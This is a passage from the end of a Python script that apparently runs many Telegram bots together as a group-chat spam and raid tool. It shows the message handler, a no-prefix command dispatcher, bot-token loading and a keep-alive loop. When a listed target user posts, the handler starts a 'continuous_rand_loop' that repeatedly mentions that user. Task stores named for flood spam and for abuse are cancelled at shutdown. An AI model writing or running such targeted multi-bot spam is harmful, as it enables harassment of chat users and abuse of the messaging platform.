        _NO_PREFIX_CMDS.update(nc_cmds)
    return _NO_PREFIX_CMDS

async def message_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message:
        return
    chat_id = update.message.chat_id
    msg_id = update.message.message_id
    text = update.message.text.strip() if update.message.text else ""
    sender_id = update.effective_user.id if update.effective_user else None

    if sender_id and sender_id in _waiting_addbots and _verify_clearance(sender_id, strict=True) and text:
        if _is_duplicate(chat_id, msg_id):
            return
        _waiting_addbots.discard(sender_id)

        if text.lstrip("/").lower() == "cancel":
            await update.message.reply_text("❌ 𝐀ᴅᴅ𝐁ᴏᴛꜱ 𝐂ᴀɴᴄᴇʟʟᴇᴅ.")
            return

        await _process_token_batch(update, text)
        return

    # Rand trigger check 
    if sender_id and chat_id in rand_targets and sender_id in rand_targets[chat_id]:
        if not _dedupe(_processed_rand, chat_id, msg_id):
            old_task = rand_tasks.get(chat_id)
            if old_task and not old_task.done():
                old_task.cancel()

            fname = (update.effective_user.first_name if update.effective_user else None) or "User"
            target_mention = f'<a href="tg://user?id={sender_id}">{html.escape(fname)}</a>'
            rand_tasks[chat_id] = asyncio.create_task(
                continuous_rand_loop(chat_id, msg_id, target_mention)
            )

    # No-Prefix dispatcher
    if sender_id and _verify_clearance(sender_id, strict=False) and text and not text.startswith("/"):
        parts = text.split()
        cmd_word = parts[0].lower()
        cmd_map = _get_cmd_map()

        if cmd_word in cmd_map:
            try:
                context.args = parts[1:]
            except Exception:
                pass
            await cmd_map[cmd_word](update, context)
            return

# ═══════════════════════════════════════════════
#              MAIN — DIPESH BOT RUNNER
# ═══════════════════════════════════════════════
def _cancel_all_tasks():
    for chats in nc_tasks.values():
        for btasks in chats.values():
            for t in btasks.values():
                t.cancel()
        chats.clear()
    for store in (rand_tasks, chudai_tasks, fspm_tasks):
        for t in store.values():
            t.cancel()
        store.clear()

async def main():
    raw_tokens = [t.strip() for t in TOKENS if isinstance(t, str) and t.strip()] + load_extra_tokens()
    unique_tokens = list(dict.fromkeys(t for t in raw_tokens if t != "YOUR_BOT_TOKEN_HERE" and ":" in t))

    if not unique_tokens:
        print("[DIPESH ERROR] No valid bot tokens configured in TOKENS or extra_tokens.json.")
        return

    await asyncio.gather(*[_launch_single_bot(tok) for tok in unique_tokens], return_exceptions=True)

    if not apps:
        print("[DIPESH ERROR] No bots started. Check your tokens and internet connection.")
        return

    print(f"[DIPESH START] Running {len(apps)} bot(s)...")

    async def _heartbeat():
        while True:
            try:
                await asyncio.sleep(300)
                _prune_done_tasks()
                print(f"[DIPESH BOTS♥] Alive — {len(apps)} bot(s) | Active GCs: {len(get_active_gcs())}")
            except asyncio.CancelledError:
                break
            except Exception:
                pass

    hb_task = asyncio.create_task(_heartbeat())

    try:
        while True:
            try:
                await asyncio.sleep(30)
                for app in list(apps):
                    try:
                        if app.updater and not app.updater.running:
                            print("[DIPESH RECOVER] Updater stopped, restarting...")
                            await app.updater.start_polling(drop_pending_updates=True)
                    except Exception:
                        pass
            except asyncio.CancelledError:
                break
            except (KeyboardInterrupt, SystemExit):
                break
            except Exception:
                await asyncio.sleep(5)
    finally:
        hb_task.cancel()
        _cancel_all_tasks()
        for app in list(apps):
            try:
                if app.updater and app.updater.running:
                    await app.updater.stop()
                await app.stop()
                await app.shutdown()
            except Exception:
                pass

if __name__ == "__main__":
    if sys.platform.startswith("win"):
        asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
    try:
        asyncio.run(main())
    except (KeyboardInterrupt, SystemExit):
        print("\n[DIPESH STOP] Shutting down cleanly...")
